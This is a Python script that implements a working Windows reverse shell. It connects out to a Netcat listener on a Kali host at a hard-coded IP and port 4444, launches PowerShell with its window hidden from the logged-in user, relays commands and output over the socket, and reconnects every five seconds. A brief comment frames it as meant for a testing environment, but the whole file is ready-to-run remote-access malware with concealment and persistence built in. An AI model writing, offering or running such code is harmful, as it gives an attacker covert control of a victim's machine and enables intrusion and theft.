import socket
import subprocess
import threading
import sys
import time

def s2p(s, p):
    """Reads input strings from the network socket and writes them to PowerShell."""
    try:
        while True:
            data = s.recv(1024)
            if len(data) > 0:
                p.stdin.write(data)
                p.stdin.flush()
            else:
                break
    except Exception:
        pass

def p2s(s, p):
    """Reads output bytes from PowerShell and streams them back across the socket."""
    try:
        while True:
            # Explicit 1-byte read handling to manage Windows buffering cycles
            s.send(p.stdout.read(1))
    except Exception:
        pass

def connect_powershell():
    # UPDATE THESE NETWORKING VARIABLES FOR YOUR TESTING ENVIRONMENT
    KALI_IP = "192.168.1.17"  # Match your target Kali host address
    PORT = 4444               # Match your active Netcat listener port

    while True:
        try:
            # Initialize streaming TCP socket object
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            
            # Configure native OS keep-alive thresholds to mitigate drop-outs
            s.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            s.settimeout(10)
            
            # Initiate connection handshake with Kali
            s.connect((KALI_IP, PORT))
            
            # Remove timeout restrictions once the pathway is verified
            s.settimeout(None)
            
            # Configure explicit startup visibility variables at the Windows API layer
            # This suppresses process indicators inside active user sessions
            info = subprocess.STARTUPINFO()
            info.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            info.wShowWindow = subprocess.SW_HIDE

            # Spawn native PowerShell process under the hidden startup layout
            p = subprocess.Popen(
                ["powershell.exe", "-NoLogo"], 
                stdout=subprocess.PIPE, 
                stderr=subprocess.STDOUT, 
                stdin=subprocess.PIPE,
                startupinfo=info,
                text=False
            )

            # Assign asynchronous workers to monitor operational streams simultaneously
            t1 = threading.Thread(target=s2p, args=[s, p], daemon=True)
            t2 = threading.Thread(target=p2s, args=[s, p], daemon=True)
            
            t1.start()
            t2.start()

            # Maintain the connection loop until the process is terminated
            p.wait()
            
        except (socket.timeout, socket.error):
            # If the link fails or drops, suppress errors and retry after a safety gap
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass
        
        # 5-second connection fallback delay to prevent system socket exhaustion
        time.sleep(5)

if __name__ == "__main__":
    # Ensure execution path parameters are maintained
    connect_powershell()
